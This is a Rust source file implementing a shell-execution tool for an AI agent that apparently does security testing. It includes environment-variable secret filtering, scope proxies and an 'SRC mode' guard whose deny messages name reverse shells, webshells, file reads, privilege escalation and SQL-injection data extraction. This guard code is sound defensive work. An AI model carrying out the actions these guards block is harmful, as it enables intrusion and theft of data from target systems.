//! Bash tool (design doc §5.8).
//!
//! Behavior:
//! - Unix: `bash -lc <command>`; Windows: `cmd /C <command>`.
//! - stdin is `/dev/null`; stdout and stderr are merged into one output file
//!   (`<tool_output_dir>/<uuid>.txt`).
//! - The shell runs in its own process group (`process_group(0)` on Unix); on timeout the
//!   whole group is killed with `killpg(SIGKILL)` (Windows: `taskkill /T /F`).
//! - The full output is persisted to disk. If it exceeds the result limit, the head and tail
//!   are kept and a `\n…[N chars truncated; full output: <path>]…\n` marker is inserted.
//! - The last line of the result is a status footer: `[exit <code>, <x.x>s]` or
//!   `[killed after <N>s timeout]`.
//! - Sensitive environment variables (names containing `KEY`, `SECRET` or `TOKEN`,
//!   case-insensitive, e.g. `ANTHROPIC_API_KEY`) are stripped from the child environment
//!   (both Unix and Windows). Setting `OXSY_BASH_KEEP_ENV=1` disables the filter.

use crate::permissions::PermissionDecision;
use crate::tasks::{self, TaskState, TaskStatus};
use crate::tools::contract::{Tool, ToolContext, ToolError, ToolResult};
use crate::traffic::proxy::{ShellTraffic, TrafficProxy, apply_proxy_env};
use async_trait::async_trait;
use schemars::JsonSchema;
use serde::Deserialize;
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::process::{ChildStderr, ChildStdout, Command};
use tokio::sync::watch;
use uuid::Uuid;

/// Lower bound for a model-supplied timeout (design doc §5.8: clamp to [1_000, 86_400_000]).
pub const MIN_TIMEOUT_MS: u64 = 1_000;
/// Upper bound for a model-supplied timeout (24 hours).
pub const MAX_TIMEOUT_MS: u64 = 86_400_000;

/// Output files up to this size are read fully into memory; larger ones only read head+tail.
const MAX_FULL_READ_BYTES: u64 = 32 * 1024 * 1024;
/// Bytes read from each end of an output file larger than `MAX_FULL_READ_BYTES`.
const EDGE_READ_BYTES: u64 = 1024 * 1024;
/// Maximum length of the command shown in the one-line activity summary.
const SUMMARY_COMMAND_MAX_CHARS: usize = 80;
/// Maximum number of output bytes persisted to a background shell task log.
pub const BACKGROUND_OUTPUT_MAX_BYTES: u64 = 50 * 1024 * 1024;
/// Pipe read chunk size for background output capture.
const BACKGROUND_OUTPUT_CHUNK_BYTES: usize = 64 * 1024;

/// Environment variable that disables the child environment filter when set to `1`.
pub const KEEP_ENV_VAR: &str = "OXSY_BASH_KEEP_ENV";
/// Per-command tag inherited by every process the shell spawns (including `setsid` /
/// reparented children), used to kill the whole tree on timeout/cancel.
const PROC_TAG_ENV: &str = "OXSY_BASH_PROC_TAG";
/// Case-insensitive substrings that mark an environment variable name as sensitive.
/// Covers API keys / tokens / secrets (design doc §5.8) plus passwords, credentials, auth
/// material, cookies/sessions and database/connection URLs that commonly embed passwords
/// (`DATABASE_URL`, `REDIS_URL`, `postgres://user:pass@host`, ...).
const SENSITIVE_ENV_MARKERS: [&str; 12] = [
    "KEY",
    "SECRET",
    "TOKEN",
    "PASSWORD",
    "PASSWD",
    "CREDENTIAL",
    "AUTH",
    "COOKIE",
    "SESSION",
    "DATABASE_URL",
    "REDIS_URL",
    "CONNECTION_STRING",
];
/// Additional sensitive substrings that only match as a suffix/whole name so ordinary
/// variables like `PWD` / `OLDPWD` are kept while `MYSQL_PWD` is stripped.
const SENSITIVE_ENV_SUFFIXES: [&str; 2] = ["_PWD", "_DSN"];
/// Exact names (case-insensitive) treated as sensitive even though they contain none of the
/// markers above.
const SENSITIVE_ENV_EXACT: [&str; 13] = [
    "DSN",
    "PGPASSFILE",
    "MONGO_URL",
    "MONGO_URI",
    "MONGODB_URI",
    "MYSQL_URL",
    "POSTGRES_URL",
    "POSTGRESQL_URL",
    "DB_URL",
    "PROXY_URL",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
];

const BASH_DESCRIPTION: &str = "Run a shell command in the working directory. \
On Unix the command runs as `bash -lc <command>`; on Windows as `cmd /C <command>`. \
stdout and stderr are captured together. Each call starts a fresh shell, so do not rely on \
`cd` or variables set in earlier calls. \
For long-running commands set `timeout_ms` (clamped to 1000..86400000 ms; defaults to the \
configured timeout); when a command times out its whole process group is killed. \
When the output is longer than the result limit, the middle is dropped (head and tail are kept) \
and the full output is saved to a file whose path appears in the truncation marker. \
The last line of the result is a status footer: `[exit <code>, <x.x>s]` on normal completion \
or `[killed after <N>s timeout]` on timeout. \
Environment variables whose names contain `KEY`, `SECRET` or `TOKEN` (case-insensitive, e.g. \
`ANTHROPIC_API_KEY`) are removed from the command's environment; set `OXSY_BASH_KEEP_ENV=1` in \
the agent's own environment to keep the full environment instead. \
Set `run_in_background=true` to launch a long-running command in its own process group and \
return immediately with a task id: stdout and stderr are appended to a log file, and you can \
read incremental output with `task_output` (using `offset` and `block=false`) and stop the whole \
process tree with `task_stop`.";

/// Input schema for the `bash` tool.
#[derive(Debug, Deserialize, JsonSchema)]
pub struct BashInput {
    /// The shell command to run.
    pub command: String,
    /// Optional timeout for this call in milliseconds. Clamped to [1000, 86400000].
    /// Defaults to the configured bash timeout (120000 ms unless configured otherwise).
    pub timeout_ms: Option<u64>,
    /// Short human-readable description of what this command does (display only).
    pub description: Option<String>,
    /// Run the command in the background and return immediately with a task id (default false).
    #[serde(default)]
    pub run_in_background: Option<bool>,
}

/// The `bash` tool.
#[derive(Debug, Default, Clone, Copy)]
pub struct BashTool;

#[derive(Clone)]
enum ExecTarget {
    Host,
    Container {
        context: crate::project_env::ContainerExecContext,
        token: String,
    },
}

impl BashTool {
    pub fn new() -> Self {
        Self
    }
}

#[async_trait]
impl Tool for BashTool {
    fn name(&self) -> &str {
        "bash"
    }

    fn description(&self) -> &str {
        BASH_DESCRIPTION
    }

    fn input_schema(&self) -> serde_json::Value {
        let schema = schemars::schema_for!(BashInput);
        let mut value = serde_json::to_value(schema).expect("BashInput schema must serialize");
        if let Some(obj) = value.as_object_mut() {
            // Metadata keywords that are noise for the model / some gateways.
            obj.remove("$schema");
            obj.remove("title");
        }
        value
    }

    fn is_read_only(&self, _input: &serde_json::Value) -> bool {
        false
    }

    fn is_concurrency_safe(&self, _input: &serde_json::Value) -> bool {
        false
    }

    fn max_result_size_chars(&self) -> usize {
        30_000
    }

    fn validate_input(&self, input: &serde_json::Value, _ctx: &ToolContext) -> Result<(), String> {
        match input.get("command").and_then(serde_json::Value::as_str) {
            Some(command) if !command.trim().is_empty() => Ok(()),
            Some(_) => Err("bash: `command` must not be empty".to_string()),
            None => Err("bash: `command` is required and must be a string".to_string()),
        }
    }

    fn permission_subject(&self, input: &serde_json::Value) -> Option<String> {
        input.get("command").and_then(serde_json::Value::as_str).map(str::to_string)
    }

    fn check_permissions(
        &self,
        input: &serde_json::Value,
        ctx: &ToolContext,
    ) -> PermissionDecision {
        if ctx.engagement_mode().is_src()
            && let Some(command) = input.get("command").and_then(serde_json::Value::as_str)
            && let Some(reason) = crate::tools::sql_guard::detect_deep_sqli_command(command)
        {
            return PermissionDecision::Deny(format!(
                "SRC mode 非破坏红线：检测到 SQL 注入深入利用（{reason}）；SRC 只允许证明性 PoC，禁止数据提取、写文件、命令执行与 sqlmap 深入导出"
            ));
        }
        if ctx.engagement_mode().is_src()
            && let Some(command) = input.get("command").and_then(serde_json::Value::as_str)
            && let Some(reason) = crate::tools::rce_guard::detect_src_rce_post_exploit_command(command)
        {
            return PermissionDecision::Deny(format!(
                "SRC mode 非破坏红线：检测到 RCE 后利用/越界行为（{reason}）；SRC 只允许无害命令证明（id/whoami/hostname/echo），禁止读文件/Webshell/反弹Shell/提权/横向/持久化"
            ));
        }
        match self.src_redline(input, ctx) {
            Some(reason) => PermissionDecision::Ask(reason),
            None => PermissionDecision::Allow,
        }
    }

    fn src_redline(
        &self,
        input: &serde_json::Value,
        ctx: &ToolContext,
    ) -> Option<String> {
        if !ctx.engagement_mode().is_src() {
            return None;
        }
        let command = input.get("command").and_then(serde_json::Value::as_str)?;
        src_write_reason(command).map(|reason| {
            format!(
                "SRC mode non-destructive policy: bash write-type command requires confirmation ({reason})"
            )
        })
    }

    fn risk_assessment(
        &self,
        input: &serde_json::Value,
        ctx: &ToolContext,
    ) -> Option<crate::tools::risk::RiskHit> {
        let command = input.get("command").and_then(serde_json::Value::as_str)?;
        let home = std::env::var("HOME")
            .ok()
            .or_else(|| std::env::var("USERPROFILE").ok())
            .map(PathBuf::from)
            .filter(|home| home.is_absolute());
        crate::tools::risk::assess_bash_command(command, &ctx.cwd, home.as_deref()).max().cloned()
    }

    async fn call(&self, input: serde_json::Value, ctx: &ToolContext) -> Result<ToolResult, ToolError> {
        let parsed: BashInput = serde_json::from_value(input)
            .map_err(|e| ToolError::new(format!("invalid input for bash: {e}")))?;
        if parsed.command.trim().is_empty() {
            return Err(ToolError::new("bash: `command` must not be empty"));
        }
        // Start the per-command proxy BEFORE the scope pre-check so the checker knows the
        // exact loopback port injected into the child (only that port may be used as a
        // loopback proxy override). Scope-enforced proxy startup must fail closed.
        let shell_traffic = shell_traffic_from_ctx(ctx);
        let proxy = match &shell_traffic {
            Some(t) => match t.start_proxy().await {
                Some(p) => Some(p),
                None if scope_proxy_required(Some(t)) => {
                    return Ok(ToolResult::error(
                        "blocked by project scope: scope-enforcing proxy failed to start; refusing to run command unproxied",
                    )
                    .with_summary("bash: scope proxy unavailable"));
                }
                None => None,
            },
            None => None,
        };
        // Project scope hard gate: pre-check the command text (URLs, schemeless targets,
        // proxy edits, target-list files, /dev/tcp, ...) before spawning either a foreground
        // or background shell. The started proxy's port and the project cwd are passed so
        // loopback proxy overrides must match the injected port and relative target-list
        // files are resolved against the project directory.
        if let Some(scope) = ctx.scope() {
            let proxy_port = proxy.as_ref().map(|p| p.addr().port());
            if let Err(e) =
                scope.check_bash_command_with_context(&parsed.command, proxy_port, Some(&ctx.cwd))
            {
                if let Some(p) = proxy {
                    p.shutdown().await;
                }
                crate::logs::log_scope_reject(
                    &crate::logs::LogContext::from_tool_ctx(ctx),
                    "bash",
                    &parsed.command,
                    &e.to_string(),
                );
                return Ok(ToolResult::error(format!("blocked by project scope: {e}"))
                    .with_summary("bash: out of scope"));
            }
        }
        let exec_target = match crate::project_env::resolve_container_for_exec(
            ctx.project_id.as_deref(),
            &ctx.cwd,
            ctx.scope(),
        )
        .await
        {
            Ok(Some(context)) => ExecTarget::Container {
                context,
                token: format!("exec-{}", Uuid::new_v4().simple()),
            },
            Ok(None) => ExecTarget::Host,
            Err(err) => {
                if let Some(p) = proxy {
                    p.shutdown().await;
                }
                let message = format!("project environment is not ready: {err}");
                return Ok(ToolResult::error(message)
                    .with_summary("bash: project environment not ready"));
            }
        };
        if parsed.run_in_background.unwrap_or(false) {
            return run_bash_background(&parsed, ctx, &exec_target, proxy).await;
        }
        let timeout_ms = match parsed.timeout_ms {
            Some(ms) => ms.clamp(MIN_TIMEOUT_MS, MAX_TIMEOUT_MS),
            None => ctx.bash_timeout_ms.max(1),
        };
        let run = run_bash(
            &parsed.command,
            &ctx.cwd,
            timeout_ms,
            &ctx.tool_output_dir,
            ctx.max_result_size_chars,
            ctx.cancel_flag(),
            proxy,
            &exec_target,
        )
        .await?;
        let summary = format!("{} → {}", summarize_command(&parsed.command), run.status_label);
        Ok(ToolResult {
            content: run.content,
            is_error: run.is_error,
            summary: Some(summary),
            images: Vec::new(),
        })
    }
}

/// Build the per-command shell traffic capture handle from the tool context.
///
/// When project scope is enforced, a local scope-enforcing proxy is ALWAYS provided even
/// when traffic capture is disabled or `ctx.traffic` is `None` (CLI / standalone contexts):
/// without it, schemeless or variable-built URLs (`curl "$H"`) would bypass scope entirely
/// (BUG-07). In that scope-only case exchanges are not recorded into a store. When scope is
/// not enforced, returns `None` if capture is disabled (historical behavior).
pub(crate) fn shell_traffic_from_ctx(ctx: &ToolContext) -> Option<ShellTraffic> {
    let enforced_scope = ctx.scope().filter(|s| s.is_enforced());
    if let Some(store) = ctx.traffic.as_ref()
        && let Some(handle) = ShellTraffic::from_store_with_scope(
            Arc::clone(store),
            ctx.caller_id.as_deref(),
            ctx.session_id.as_deref(),
            ctx.project_id.as_deref(),
            ctx.scope(),
        )
    {
        return Some(handle);
    }
    enforced_scope.map(|scope| {
        ShellTraffic::from_scope(
            scope,
            ctx.caller_id.as_deref(),
            ctx.session_id.as_deref(),
            ctx.project_id.as_deref(),
        )
    })
}

/// Whether a shell traffic handle carries an enforced project scope (proxy startup must
/// then fail closed rather than silently running the command unproxied).
pub(crate) fn scope_proxy_required(traffic: Option<&ShellTraffic>) -> bool {
    traffic
        .and_then(|t| t.config.scope.as_ref())
        .is_some_and(|s| s.is_enforced())
}

/// Static SRC non-destructive policy helper: returns a short reason when `command` contains
/// a network write-type invocation (`curl` POST/PUT/DELETE/PATCH or data/upload flags without
/// a safe method override, `wget --post-*`/`--method`, HTTPie write method). Used by both
/// `BashTool::check_permissions` and `PermissionChecker`'s SRC gate so write commands require
/// explicit confirmation rather than running silently (BUG-32).
pub(crate) fn src_write_reason(command: &str) -> Option<String> {
    let inherited = std::collections::HashMap::new();
    src_write_reason_depth(command, 0, &inherited)
}

fn src_is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

fn src_pure_var(word: &str) -> bool {
    let rest = word.strip_prefix('$').unwrap_or("");
    let name = rest
        .strip_prefix('{')
        .and_then(|r| r.strip_suffix('}'))
        .unwrap_or(rest);
    !name.is_empty()
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        && !name.chars().next().is_some_and(|c| c.is_ascii_digit())
}

fn src_expand_vars(input: &str, vars: &std::collections::HashMap<String, String>) -> String {
    if !input.contains('$') || vars.is_empty() {
        return input.to_string();
    }
    let chars: Vec<char> = input.chars().collect();
    let mut out = String::with_capacity(input.len());
    let mut i = 0usize;
    while i < chars.len() {
        if chars[i] != '$' {
            out.push(chars[i]);
            i += 1;
            continue;
        }
        if chars.get(i + 1) == Some(&'{') {
            let mut j = i + 2;
            while j < chars.len() && chars[j] != '}' {
                j += 1;
            }
            if j < chars.len() {
                let name: String = chars[i + 2..j].iter().collect();
                if let Some(value) = vars.get(&name) {
                    out.push_str(value);
                    i = j + 1;
                    continue;
                }
            }
        } else if chars.get(i + 1).is_some_and(|c| c.is_ascii_alphabetic() || *c == '_') {
            let mut j = i + 1;
            while j < chars.len() && (chars[j].is_ascii_alphanumeric() || chars[j] == '_') {
                j += 1;
            }
            let name: String = chars[i + 1..j].iter().collect();
            if let Some(value) = vars.get(&name) {
                out.push_str(value);
                i = j;
                continue;
            }
        }
        out.push('$');
        i += 1;
    }
    out
}

fn src_expand_words(words: &[String], vars: &std::collections::HashMap<String, String>) -> Vec<String> {
    let mut out = Vec::new();
    for word in words {
        if word.starts_with('\u{b}') {
            out.push(word.clone());
            continue;
        }
        let replaced = src_expand_vars(word, vars);
        if replaced != *word && src_pure_var(word) && replaced.split_whitespace().count() > 1 {
            out.extend(replaced.split_whitespace().map(str::to_string));
        } else {
            out.push(replaced);
        }
    }
    out
}

fn src_split_segments(tokens: &[String]) -> Vec<Vec<String>> {
    let mut segs = Vec::new();
    let mut cur: Vec<String> = Vec::new();
    for token in tokens {
        if matches!(
            token.as_str(),
            "\u{1}" | "\u{2}" | "\u{3}" | "\u{4}" | "\u{5}" | "\u{6}" | "\u{8}" | "\u{9}" | "\u{e}"
        ) {
            if !cur.is_empty() {
                segs.push(std::mem::take(&mut cur));
            }
            continue;
        }
        cur.push(token.clone());
    }
    if !cur.is_empty() {
        segs.push(cur);
    }
    segs
}

/// Find the effective command word in a segment, recording variable assignments, stripping
/// shell wrappers (`sudo`, `env`, `xargs`, ...) and skipping structural words (`{`, `}`).
fn src_command_index(words: &[String], vars: &mut std::collections::HashMap<String, String>) -> Option<usize> {
    let mut i = 0usize;
    while i < words.len() {
        let word = words[i].as_str();
        if word.starts_with('\u{b}') {
            // Redirection operator; skip its target word as well.
            i += 2;
            continue;
        }
        if matches!(word, "{" | "}" | "(" | ")" | "do" | "then" | "else" | "elif" | "fi" | "done" | "!" | "in") {
            i += 1;
            continue;
        }
        if src_is_assignment(word) {
            if let Some((name, value)) = word.split_once('=') {
                let expanded = src_expand_vars(value, vars);
                vars.insert(name.to_string(), expanded);
            }
            i += 1;
            continue;
        }
        let base = crate::scope::bash_tool_basename(word).unwrap_or_default();
        if matches!(base.as_str(), "export" | "readonly" | "local" | "declare" | "typeset") {
            for arg in &words[i + 1..] {
                if src_is_assignment(arg)
                    && let Some((name, value)) = arg.split_once('=')
                {
                    let expanded = src_expand_vars(value, vars);
                    vars.insert(name.to_string(), expanded);
                }
            }
            return None;
        }
        let mut advanced = false;
        match base.as_str() {
            "sudo" | "doas" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].as_str();
                    let takes = matches!(flag, "-u" | "-g" | "-h" | "-p" | "-C" | "-D" | "-r" | "-t" | "-T" | "-U");
                    i += if takes && i + 1 < words.len() { 2 } else { 1 };
                }
                advanced = true;
            }
            "env" => {
                i += 1;
                while i < words.len() {
                    let w = words[i].as_str();
                    if w == "-u" || w == "--unset" {
                        i += 2;
                    } else if w.starts_with('-') {
                        i += 1;
                    } else if src_is_assignment(w) {
                        if let Some((name, value)) = w.split_once('=') {
                            let expanded = src_expand_vars(value, vars);
                            vars.insert(name.to_string(), expanded);
                        }
                        i += 1;
                    } else {
                        break;
                    }
                }
                advanced = true;
            }
            "nice" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].as_str();
                    i += if matches!(flag, "-n" | "--adjustment") && i + 1 < words.len() { 2 } else { 1 };
                }
                advanced = true;
            }
            "timeout" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].as_str();
                    let takes = matches!(flag, "-s" | "--signal" | "-k" | "--kill-after");
                    i += if takes && i + 1 < words.len() { 2 } else { 1 };
                }
                if i < words.len() {
                    i += 1; // duration
                }
                advanced = true;
            }
            "stdbuf" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].as_str();
                    let takes = matches!(flag, "-i" | "-o" | "-e" | "--input" | "--output" | "--error");
                    i += if takes && i + 1 < words.len() { 2 } else { 1 };
                }
                advanced = true;
            }
            "xargs" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    let flag = words[i].as_str();
                    let takes = matches!(
                        flag,
                        "-I" | "-n" | "-P" | "-s" | "-L" | "-d" | "-E" | "-a" | "--arg-file" | "--replace"
                    );
                    i += if takes && i + 1 < words.len() { 2 } else { 1 };
                }
                advanced = true;
            }
            "command" | "nohup" | "time" | "exec" | "builtin" | "setsid" | "fakeroot" | "ionice" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    i += 1;
                }
                advanced = true;
            }
            _ => {}
        }
        if advanced {
            continue;
        }
        return Some(i);
    }
    None
}

fn src_curl_write_reason(args: &[String]) -> Option<String> {
    use crate::traffic::replay::is_safe_probe_method;
    let mut method: Option<String> = None;
    let mut has_data = false;
    let mut has_upload_or_form = false;
    let mut force_get = false;
    let mut i = 0usize;
    while i < args.len() {
        let a = args[i].as_str();
        match a {
            "-G" | "--get" => force_get = true,
            "-X" | "--request" => {
                if let Some(m) = args.get(i + 1) {
                    method = Some(m.trim().to_ascii_uppercase());
                    i += 1;
                }
            }
            "-d" | "--data" | "--data-raw" | "--data-binary" | "--data-ascii"
            | "--data-urlencode" | "--json" => {
                has_data = true;
                i += 1;
            }
            "-F" | "--form" | "--form-string" | "-T" | "--upload-file" => {
                has_upload_or_form = true;
                i += 1;
            }
            _ => {
                if let Some(v) = a.strip_prefix("--request=") {
                    method = Some(v.trim().to_ascii_uppercase());
                } else if let Some(v) = a.strip_prefix("-X")
                    && !v.is_empty()
                {
                    method = Some(v.trim().to_ascii_uppercase());
                } else if a.starts_with("--data") && a.contains('=') {
                    has_data = true;
                } else if a.starts_with("--json") && a.contains('=') {
                    has_data = true;
                } else if a.starts_with("-d") && !a.starts_with("--") && a.len() > 2 {
                    has_data = true;
                } else if (a.starts_with("-F") && !a.starts_with("--") && a.len() > 2)
                    || a.starts_with("--form=")
                    || a.starts_with("--form-string=")
                {
                    has_upload_or_form = true;
                } else if (a.starts_with("-T") && !a.starts_with("--") && a.len() > 2)
                    || a.starts_with("--upload-file=")
                {
                    has_upload_or_form = true;
                }
            }
        }
        i += 1;
    }
    let effective = method.unwrap_or_else(|| {
        if has_upload_or_form {
            "PUT".to_string()
        } else if has_data && !force_get {
            "POST".to_string()
        } else {
            "GET".to_string()
        }
    });
    if !is_safe_probe_method(&effective) {
        Some(format!("curl request uses write method/payload `{effective}`"))
    } else {
        None
    }
}

fn src_wget_write_reason(args: &[String]) -> Option<String> {
    use crate::traffic::replay::is_safe_probe_method;
    let mut method: Option<String> = None;
    let mut has_post = false;
    let mut i = 0usize;
    while i < args.len() {
        let a = args[i].as_str();
        match a {
            "--method" => {
                if let Some(m) = args.get(i + 1) {
                    method = Some(m.trim().to_ascii_uppercase());
                    i += 1;
                }
            }
            "--post-data" | "--post-file" | "--body-data" | "--body-file" => {
                has_post = true;
                i += 1;
            }
            _ => {
                if let Some(v) = a.strip_prefix("--method=") {
                    method = Some(v.trim().to_ascii_uppercase());
                }
                if a.starts_with("--post-data=")
                    || a.starts_with("--post-file=")
                    || a.starts_with("--body-data=")
                    || a.starts_with("--body-file=")
                {
                    has_post = true;
                }
            }
        }
        i += 1;
    }
    let effective = method.unwrap_or_else(|| if has_post { "POST".into() } else { "GET".into() });
    if !is_safe_probe_method(&effective) {
        Some(format!("wget request uses write method/payload `{effective}`"))
    } else {
        None
    }
}

fn src_httpie_write_reason(args: &[String]) -> Option<String> {
    let mut saw_data_item = false;
    for a in args {
        if a.starts_with('-') {
            continue;
        }
        let up = a.trim().to_ascii_uppercase();
        if matches!(up.as_str(), "POST" | "PUT" | "PATCH" | "DELETE") {
            return Some(format!("HTTPie request method `{up}`"));
        }
        if !a.contains("://") && !a.contains('?') {
            if let Some((name, _)) = a.split_once('=') {
                let name = name.strip_suffix(':').unwrap_or(name);
                if !name.is_empty()
                    && name
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '[' | ']'))
                {
                    saw_data_item = true;
                }
            }
            if let Some((name, rest)) = a.split_once('@')
                && !name.is_empty()
                && (rest.starts_with('/') || rest.starts_with("./") || rest.starts_with("../"))
                && name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '[' | ']'))
            {
                saw_data_item = true;
            }
        }
    }
    if saw_data_item {
        Some("HTTPie request carries a data item (implies POST)".to_string())
    } else {
        None
    }
}

fn src_write_reason_depth(
    command: &str,
    depth: usize,
    inherited: &std::collections::HashMap<String, String>,
) -> Option<String> {
    if depth > 12 {
        return Some("Nested shell/command wrappers are too deep to inspect for write requests".to_string());
    }
    let mut vars = inherited.clone();
    let tokens = crate::scope::tokenize_bash_words(command);
    for raw_seg in src_split_segments(&tokens) {
        let words = src_expand_words(&raw_seg, &vars);
        let Some(idx) = src_command_index(&words, &mut vars) else { continue };
        let head_word = &words[idx];
        let head_expanded = src_expand_vars(head_word, &vars);
        let base = crate::scope::bash_tool_basename(&head_expanded).unwrap_or_default();
        let args = &words[idx + 1..];
        match base.as_str() {
            "curl" => {
                if let Some(reason) = src_curl_write_reason(args) {
                    return Some(reason);
                }
            }
            "wget" => {
                if let Some(reason) = src_wget_write_reason(args) {
                    return Some(reason);
                }
            }
            "http" | "https" | "xh" => {
                if let Some(reason) = src_httpie_write_reason(args) {
                    return Some(reason);
                }
            }
            "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash" | "mksh" | "fish" | "csh" | "tcsh" => {
                let mut i = 0usize;
                while i < args.len() {
                    let a = args[i].as_str();
                    if a == "--" {
                        break;
                    }
                    if a == "-c"
                        || a == "--command"
                        || (a.starts_with('-')
                            && !a.starts_with("--")
                            && a.len() > 1
                            && a.contains('c'))
                    {
                        if let Some(script) = args.get(i + 1) {
                            if let Some(reason) = src_write_reason_depth(script, depth + 1, &vars) {
                                return Some(reason);
                            }
                        }
                        break;
                    }
                    if matches!(a, "-o" | "+o" | "--rcfile" | "--init-file") {
                        i += 2;
                        continue;
                    }
                    i += 1;
                }
            }
            "eval" => {
                let body = args.join(" ");
                if !body.trim().is_empty()
                    && let Some(reason) = src_write_reason_depth(&body, depth + 1, &vars)
                {
                    return Some(reason);
                }
            }
            _ => {}
        }
    }
    None
}

struct HostProxyRelay {
    port: u16,
    shutdown: watch::Sender<bool>,
    handle: Option<tokio::task::JoinHandle<()>>,
}

impl HostProxyRelay {
    async fn start(upstream_port: u16) -> Result<Self, String> {
        let listener = TcpListener::bind(("0.0.0.0", 0))
            .await
            .map_err(|err| format!("bind proxy relay failed: {err}"))?;
        let port = listener
            .local_addr()
            .map_err(|err| format!("proxy relay local_addr failed: {err}"))?
            .port();
        let (shutdown, mut rx) = watch::channel(false);
        let handle = tokio::spawn(async move {
            loop {
                tokio::select! {
                    changed = rx.changed() => {
                        if changed.is_err() || *rx.borrow() {
                            break;
                        }
                    }
                    accepted = listener.accept() => {
                        match accepted {
                            Ok((mut inbound, _)) => {
                                tokio::spawn(async move {
                                    if let Ok(mut upstream) =
                                        TcpStream::connect(("127.0.0.1", upstream_port)).await
                                    {
                                        let _ = tokio::io::copy_bidirectional(&mut inbound, &mut upstream).await;
                                    }
                                });
                            }
                            Err(_) => break,
                        }
                    }
                }
            }
        });
        Ok(Self { port, shutdown, handle: Some(handle) })
    }

    async fn shutdown(mut self) {
        let _ = self.shutdown.send(true);
        if let Some(handle) = self.handle.take() {
            let _ = tokio::time::timeout(Duration::from_secs(2), handle).await;
        }
    }
}

fn container_proxy_env(relay_port: u16) -> Vec<(String, String)> {
    let url = format!("http://host.docker.internal:{relay_port}");
    let no_proxy = format!(
        "127.0.0.1:{relay_port},localhost:{relay_port},[::1]:{relay_port}");
    let mut out = Vec::new();
    for key in ["HTTP_PROXY", "http_proxy", "HTTPS_PROXY", "https_proxy", "ALL_PROXY", "all_proxy"] {
        out.push((key.to_string(), url.clone()));
    }
    for key in ["NO_PROXY", "no_proxy"] {
        out.push((key.to_string(), no_proxy.clone()));
    }
    out
}

struct ContainerAux {
    relay: Option<HostProxyRelay>,
    transient_port: Option<u16>,
    context: Option<crate::project_env::ContainerExecContext>,
    token: Option<String>,
    proxy_port: Option<u16>,
}

impl ContainerAux {
    async fn start(exec_target: &ExecTarget, proxy: Option<&TrafficProxy>) -> Self {
        match exec_target {
            ExecTarget::Host => Self {
                relay: None,
                transient_port: None,
                context: None,
                token: None,
                proxy_port: None,
            },
            ExecTarget::Container { context, token } => {
                let mut relay = None;
                let mut transient_port = None;
                let mut proxy_port = None;
                if let Some(proxy) = proxy {
                    let upstream_port = proxy.addr().port();
                    proxy_port = Some(upstream_port);
                    match HostProxyRelay::start(upstream_port).await {
                        Ok(started) => {
                            let port = started.port;
                            proxy_port = Some(port);
                            if context.allow_transient_port(port).await {
                                transient_port = Some(port);
                            }
                            relay = Some(started);
                        }
                        Err(err) => {
                            tracing::warn!(%err, "failed to start host proxy relay for container command");
                        }
                    }
                }
                Self {
                    relay,
                    transient_port,
                    context: Some(context.clone()),
                    token: Some(token.clone()),
                    proxy_port,
                }
            }
        }
    }

    fn proxy_env(&self) -> Option<Vec<(String, String)>> {
        self.proxy_port.map(container_proxy_env)
    }

    async fn cleanup(mut self) {
        if let Some(port) = self.transient_port.take()
            && let Some(context) = self.context.take()
        {
            context.release_transient_port(port).await;
        }
        if let Some(relay) = self.relay.take() {
            relay.shutdown().await;
        }
    }

    async fn kill_inner(&self) {
        if let (Some(context), Some(token)) = (&self.context, &self.token) {
            context.kill_token(token).await;
        }
    }
}

async fn kill_container_target(exec_target: &ExecTarget) {
    if let ExecTarget::Container { context, token } = exec_target {
        context.kill_token(token).await;
    }
}

/// Launch `command` in its own process group in the background, redirecting stdout and stderr
/// to `<tasks_dir>/<task_id>.log` and registering a `TaskKind::Bash` task in `ctx.tasks`.
/// Returns immediately; a spawned monitor task waits for exit and records the outcome.
async fn run_bash_background(
    parsed: &BashInput,
    ctx: &ToolContext,
    exec_target: &ExecTarget,
    proxy: Option<TrafficProxy>,
) -> Result<ToolResult, ToolError> {
    let tasks = ctx.tasks.clone().ok_or_else(|| {
        ToolError::new("bash: run_in_background requires a task registry, but task registry is not available")
    })?;
    let tasks_dir = tasks::bash_tasks_dir();
    std::fs::create_dir_all(&tasks_dir).map_err(|e| {
        ToolError::new(format!("failed to create tasks directory {}: {e}", tasks_dir.display()))
    })?;

    let task_id = loop {
        let candidate = format!("b-{}", &Uuid::new_v4().to_string()[..8]);
        if tasks.get(&candidate).is_none() {
            break candidate;
        }
    };
    let log_path: PathBuf = tasks_dir.join(format!("{task_id}.log"));
    let log_file = std::fs::OpenOptions::new()
        .create(true)
        .truncate(true)
        .write(true)
        .open(&log_path)
        .map_err(|e| {
            ToolError::new(format!("failed to create log file {}: {e}", log_path.display()))
        })?;

    let cwd = ctx.cwd.clone();
    let proc_tag = Uuid::new_v4().simple().to_string();
    let aux = ContainerAux::start(exec_target, proxy.as_ref()).await;
    let mut cmd = match build_command(
        &parsed.command,
        &cwd,
        None,
        proxy.as_ref(),
        exec_target,
        aux.proxy_env().as_deref(),
        Some(&proc_tag),
    ) {
        Ok(cmd) => cmd,
        Err(err) => {
            aux.cleanup().await;
            if let Some(p) = proxy {
                p.shutdown().await;
            }
            let _ = std::fs::remove_file(&log_path);
            return Err(err);
        }
    };
